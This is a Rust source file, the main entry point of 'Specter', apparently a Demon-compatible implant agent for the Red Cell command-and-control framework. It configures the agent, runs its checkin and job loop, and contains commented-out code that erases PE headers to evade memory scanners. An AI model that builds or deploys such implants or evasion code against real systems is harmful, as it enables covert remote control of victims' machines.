//! Specter — Rust Demon-compatible agent for Red Cell C2.
//!
//! Implements the Demon binary protocol (0xDEADBEEF magic, AES-256-CTR,
//! per-agent key exchange) for full compatibility with the Red Cell teamserver.

use tracing::info;

use specter::{SpecterAgent, SpecterConfig};

// A single-threaded async executor is sufficient for a C2 agent: all I/O is
// sequential (init → loop: checkin, get-job, dispatch).  The multi-thread
// default creates several OS threads and opens many overlapped-I/O contexts at
// startup, which on resource-constrained Windows VMs can exhaust the
// non-paged-pool TCP send-buffer quota (WSAENOBUFS / os error 10055).
#[tokio::main(flavor = "current_thread")]
async fn main() -> anyhow::Result<()> {
    tracing_subscriber::fmt().with_max_level(log_level_from_env()).init();

    info!("specter agent starting");

    let config = SpecterConfig::from_sources(std::env::args_os(), std::env::vars_os())?;
    let mut agent = SpecterAgent::new(config)?;

    // Erase the MZ/PE signature from the module image so that memory scanners
    // cannot identify this process as a Portable Executable by its header.
    //
    // Run after [`SpecterAgent::new`] so the primary HTTP `reqwest` client is
    // constructed before any code mutates the PE header page.
    // PE header stomping disabled for testing — it prevents thread spawning
    // and may interfere with socket operations on low-RAM VMs.
    // if let Err(e) = specter::pe_stomp::stomp_pe_headers() {
    //     warn!("PE header stomp failed: {e}");
    // }

    info!(agent_id = format_args!("0x{:08X}", agent.agent_id()), "agent ready");

    agent.run().await?;

    Ok(())
}

/// 把 `RUST_LOG` 的等级词映射为最大日志等级。
///
/// 载荷体积敏感，这里不引入 `env-filter`（会连带编译 regex）；只识别
/// error/warn/info/debug/trace 五个等级词，未设置或无法识别时按 info 处理。
fn log_level_from_env() -> tracing::Level {
    let Ok(raw) = std::env::var("RUST_LOG") else {
        return tracing::Level::INFO;
    };
    match raw.trim().to_ascii_lowercase().as_str() {
        "error" => tracing::Level::ERROR,
        "warn" => tracing::Level::WARN,
        "debug" => tracing::Level::DEBUG,
        "trace" => tracing::Level::TRACE,
        _ => tracing::Level::INFO,
    }
}
